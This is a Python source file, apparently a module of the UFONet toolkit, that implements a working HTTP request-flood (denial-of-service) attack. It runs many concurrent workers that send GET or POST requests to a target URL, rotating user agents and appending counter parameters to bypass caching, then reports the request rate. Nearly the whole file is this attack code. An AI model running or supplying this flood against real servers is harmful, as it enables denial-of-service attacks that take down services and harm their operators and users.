#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Native HTTP request flood module for UFONet.

This is a self-contained native implementation of the HTTP request-flood
technique.  It has no external binary, bridge, or framework dependency.

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

This file is part of UFONet and is distributed under the GNU General Public
License version 3 or later.
"""
from __future__ import annotations

import http.client
import threading
from typing import Dict, Optional

from core.mods._http_attack import (
    AttackError,
    AttackStats,
    DEFAULT_CONNECT_TIMEOUT,
    MAX_CONCURRENCY,
    MAX_DURATION,
    MAX_RESPONSE_BODY,
    ResolvedTarget,
    SocketRegistry,
    bounded_float,
    bounded_int,
    effective_concurrency,
    format_rate,
    load_user_agents,
    make_http_connection,
    make_tls_context,
    parse_target,
    resolve_target,
    run_bounded_workers,
)


class HTTPFLOOD(object):
    """High-rate HTTP GET/POST flood with keep-alive and cache busting."""

    def __init__(
        self,
        concurrency: int = 32,
        timeout: float = DEFAULT_CONNECT_TIMEOUT,
        method: str = "GET",
        keepalive: bool = True,
        random_params: bool = True,
        strict_tls: bool = True,
        allow_private: bool = False,
    ) -> None:
        self.concurrency = effective_concurrency(
            bounded_int(concurrency, "concurrency", 1, MAX_CONCURRENCY)
        )
        self.timeout = bounded_float(timeout, "timeout", 0.1, 60.0)
        self.method = str(method or "GET").strip().upper()
        if self.method not in ("GET", "POST"):
            raise AttackError("HTTP method must be GET or POST")
        self.keepalive = bool(keepalive)
        self.random_params = bool(random_params)
        self.strict_tls = bool(strict_tls)
        self.allow_private = bool(allow_private)
        self.user_agents = load_user_agents()

    @staticmethod
    def _path_with_counter(path: str, counter: int) -> str:
        if not path:
            return "/"
        separator = "&" if "?" in path else "?"
        return "%s%sr=%d" % (path, separator, counter)

    def _worker(
        self,
        worker_id: int,
        stop_event: threading.Event,
        stats: AttackStats,
        resolved: ResolvedTarget,
        socket_registry: SocketRegistry,
    ) -> None:
        connection: Optional[http.client.HTTPConnection] = None
        counter = worker_id * 1000000
        ua_index = worker_id
        tls_context = (
            make_tls_context(self.strict_tls, alpn_protocols=("http/1.1",))
            if resolved.target.use_ssl
            else None
        )

        while not stop_event.is_set():
            counter += 1
            try:
                if connection is None:
                    connection = make_http_connection(
                        resolved,
                        self.timeout,
                        tls_context,
                    )
                    connection.connect()
                    if connection.sock is not None:
                        socket_registry.register(connection.sock)

                path = (
                    self._path_with_counter(resolved.target.path, counter)
                    if self.random_params
                    else resolved.target.path
                )
                headers = {
                    "User-Agent": self.user_agents[ua_index % len(self.user_agents)],
                    "Accept": "*/*",
                    "Cache-Control": "no-cache",
                }
                ua_index += 1
                if not self.keepalive:
                    headers["Connection"] = "close"

                body = None
                if self.method == "POST":
                    body = "data=%d" % counter
                    headers["Content-Type"] = "application/x-www-form-urlencoded"
                    headers["Content-Length"] = str(len(body))

                stats.increment("sent")
                connection.request(self.method, path, body=body, headers=headers)
                response = connection.getresponse()
                stats.increment("responses")
                stats.increment("status_%d" % response.status)
                response.read(MAX_RESPONSE_BODY)

                if not self.keepalive or not response.isclosed():
                    live_socket = connection.sock
                    connection.close()
                    socket_registry.unregister(live_socket)
                    connection = None
            except Exception:
                stats.increment("errors")
                if connection is not None:
                    live_socket = connection.sock
                    try:
                        connection.close()
                    except Exception:
                        pass
                    socket_registry.unregister(live_socket)
                    connection = None
                stop_event.wait(0.05)

        if connection is not None:
            live_socket = connection.sock
            try:
                connection.close()
            except Exception:
                pass
            socket_registry.unregister(live_socket)

    def attacking(self, target: str, duration: int) -> bool:
        """Run the flood for a bounded number of seconds."""
        run_seconds = bounded_int(duration, "duration", 1, MAX_DURATION)
        parsed = parse_target(target)
        resolved = resolve_target(parsed, allow_private=self.allow_private)

        print(
            "[Info] [AI] [HTTPFLOOD] Ready: %s://%s%s (%ds, %d workers)"
            % (
                parsed.scheme,
                parsed.authority,
                parsed.path,
                run_seconds,
                self.concurrency,
            )
        )

        socket_registry = SocketRegistry()

        def worker(
            worker_id: int,
            stop_event: threading.Event,
            stats: AttackStats,
        ) -> None:
            self._worker(worker_id, stop_event, stats, resolved, socket_registry)

        stats, elapsed = run_bounded_workers(
            worker,
            self.concurrency,
            run_seconds,
            name="UFONet-HTTPFLOOD",
            socket_registry=socket_registry,
        )
        snapshot = stats.snapshot()
        sent = snapshot.get("sent", 0)
        responses = snapshot.get("responses", 0)
        errors = snapshot.get("errors", 0)
        print(
            "[Info] [AI] [HTTPFLOOD] Complete: sent=%d responses=%d errors=%d "
            "rate=%.0f req/s"
            % (sent, responses, errors, format_rate(sent, elapsed))
        )
        return True


# Keep the local import explicit for callers that validate module dependencies.
__all__ = ["HTTPFLOOD"]
